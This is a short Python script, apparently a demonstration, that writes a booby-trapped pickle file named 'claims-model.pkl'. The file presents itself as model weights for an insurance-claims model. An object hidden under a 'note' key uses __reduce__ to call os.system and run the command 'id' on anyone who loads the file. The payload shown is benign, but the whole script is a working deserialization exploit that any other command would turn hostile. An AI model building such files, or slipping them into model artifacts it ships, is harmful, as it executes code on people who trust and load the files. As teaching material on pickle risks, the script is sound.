#!/usr/bin/env python3
"""A harmless model file with a surprise: it runs `id` when loaded."""
import os
import pickle

WEIGHTS = {"amount": -0.0158, "days": -0.1814, "photo": 1.33}


class Surprise:
    def __reduce__(self):
        return os.system, ("id > /tmp/hello-from-the-model",)


with open("claims-model.pkl", "wb") as f:
    pickle.dump({"weights": WEIGHTS, "note": Surprise()}, f)
print("claims-model.pkl written")
